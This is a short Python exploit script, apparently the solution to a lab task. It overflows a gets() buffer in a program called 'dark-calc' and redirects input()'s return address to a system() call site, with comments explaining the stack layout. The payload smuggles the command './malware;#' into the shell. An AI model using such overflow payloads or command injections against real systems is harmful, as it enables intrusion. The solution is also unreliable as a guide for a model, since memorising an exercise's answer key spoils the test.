#!/usr/bin/env python3
"""Task 1: 利用 dark-calc 中 input() 的栈溢出漏洞执行 ./malware。

攻击思路
--------
input() 的栈帧：

    rbp-0x10 : char expression[16]     <- gets() 的目标，没有任何长度检查
    rbp+0x00 : 保存的 rbp
    rbp+0x08 : input() 的返回地址      <- 我们要篡改的数据

expression 只有 16 字节，所以只要输入超过 16 字节，多出来的数据就会依次
覆盖保存的 rbp（8 字节）和 input() 的返回地址（8 字节）。

把返回地址改成 `eval+0x94`（0x401a6b）处的两条指令：

    401a6b: mov  edi, 0x6030d0      ; edi = command_buf
    401a70: call system@plt

等价于直接执行 system(command_buf)，而 command_buf 里正是 gets() 之后由
strcpy() 复制过去的那段输入。于是只要让输入以 "./malware;#" 开头，`#` 之后
的所有内容都会被 /bin/sh 当作注释，实际执行的命令就只剩下 ./malware。

偏移表：
    0x00 - 0x0f  16 字节填充（覆盖 expression）
    0x10 - 0x17  保存的 rbp（任意 8 字节）
    0x18 - 0x1f  input() 的返回地址 -> 0x401a6b
"""

import struct
import sys


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


COMMAND_BUF = 0x6030D0        # char command_buf[MAXLEN+16]
SYSTEM_CALL_SITE = 0x401A6B   # mov edi, command_buf ; call system@plt

payload = b""
payload += b"./malware;#"       # 真正要执行的命令，'#' 注释掉后面的垃圾字节
payload += b"A" * 13            # 填充到返回地址的偏移（0x18 = 24）
payload += p64(SYSTEM_CALL_SITE)

assert len(payload) == 32, len(payload)
sys.stdout.buffer.write(payload)
